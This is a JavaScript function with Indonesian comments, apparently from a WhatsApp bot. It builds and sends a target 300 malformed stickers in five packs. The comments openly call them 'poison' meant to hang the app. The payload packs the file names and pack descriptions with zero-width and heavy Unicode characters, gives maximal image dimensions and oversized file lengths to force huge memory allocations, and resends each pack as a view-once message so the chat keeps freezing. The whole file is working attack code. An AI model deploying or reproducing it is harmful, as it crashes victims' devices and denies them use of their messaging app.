async function stickerFreezeGacor(sock, target, customText) {
  // Karakter racun untuk bikin parser teks WhatsApp hang
  const ZW = '\u200B\u200C\u200D\u034F\u2060\u2061\u2062\u2063\u2064\uFEFF';
  const SMP = 'ꦽ𠜎𠜱𠝹𠱓𠱸𠲖𠳏';
  
  // Fungsi bikin teks raksasa (seperti "ꦽ".repeat(500000) di blank.js)
  const heavy = (n) => { 
    let s = ''; 
    while (s.length < n) s += ZW + SMP; 
    return s.slice(0, n); 
  };

  // Bikin 1 Pack (60 Stiker)
  const makePack = (variant) => ({
    stickerPackMessage: {
      stickers: Array.from({ length: 60 }, (_, i) => ({
        // 2000 karakter aneh per stiker
        fileName: heavy(2000) + '_' + variant + '_' + i + '.webp',
        isAnimated: true,
        isLottie: false,
        mimetype: 'image/webp',
        
        // RACUN UTAMA: Dimensi maksimal (16383x16383)
        // Memaksa WhatsApp alokasi RAM ~1 GB per stiker
        width: 16383, 
        height: 16383,
        
        // Angka raksasa biar client nyoba pre-alloc buffer gede
        fileLength: 9999999999999, 
        directPath: '/v/fake_' + variant + '_' + i + '.enc',
        fileSha256: '4HrZL3oZ4aeQlBwN9oNxiJprYepIKT7NBpYvnsKdD2s=',
        fileEncSha256: '1ZRiTM82lG+D768YT6gG3bsQCiSoGM8BQo7sHXuXT2k=',
        mediaKey: 'X9cUIsOIjj3QivYhEpq4t4Rdhd8EfD5wGoy9TNkk6Nk='
      })),
      fileLength: 9999999999999,
      fileSha256: '4HrZL3oZ4aeQlBwN9oNxiJprYepIKT7NBpYvnsKdD2s=',
      fileEncSha256: '1ZRiTM82lG+D768YT6gG3bsQCiSoGM8BQo7sHXuXT2k=',
      mediaKey: 'X9cUIsOIjj3QivYhEpq4t4Rdhd8EfD5wGoy9TNkk6Nk=',
      directPath: '/v/fake_pack_' + variant + '.enc',
      
      // 30.000 karakter racun di deskripsi pack
      packDescription: heavy(30000), 
      mediaKeyTimestamp: '1741150286',
      trayIconFileName: 'tray.png',
      thumbnailDirectPath: '/v/fake_thumb.enc',
      thumbnailSha256: 'R6igHHOD7+oEoXfNXT+5i79ugSRoyiGMI/h8zxH/vcU=',
      thumbnailEncSha256: 'xEzAq/JvY6S6q02QECdxOAzTkYmcmIBdHTnJbp3hsF8=',
      thumbnailHeight: 16383,
      thumbnailWidth: 16383,
      stickerPackSize: 9999999999999,
      stickerPackOrigin: '1'
    }
  });

  // Tembak 5 Pack sekaligus (5 x 60 = 300 Stiker Raksasa masuk ke chat)
  for (let v = 0; v < 5; v++) {
    try {
      const pack = makePack('v' + v);
      
      // 1. Kirim sebagai pesan stiker biasa
      const m1 = generateWAMessageFromContent(target, pack, { isSecret: false });
      await sock.relayMessage(target, m1.message, { messageId: m1.key.id });
      
      // 2. Kirim di dalam ViewOnce (biar tiap scroll ke atas, nge-hang lagi)
      const m2 = generateWAMessageFromContent(target, {
        viewOnceMessage: {
          message: {
            messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
            ...pack
          }
        }
      }, {});
      await sock.relayMessage(target, m2.message, { messageId: m2.key.id });
      
      await new Promise(r => setTimeout(r, 500)); // Jeda antar pack
    } catch (e) {
      console.error('[STICKER-GACOR]', e.message);
    }
  }
}
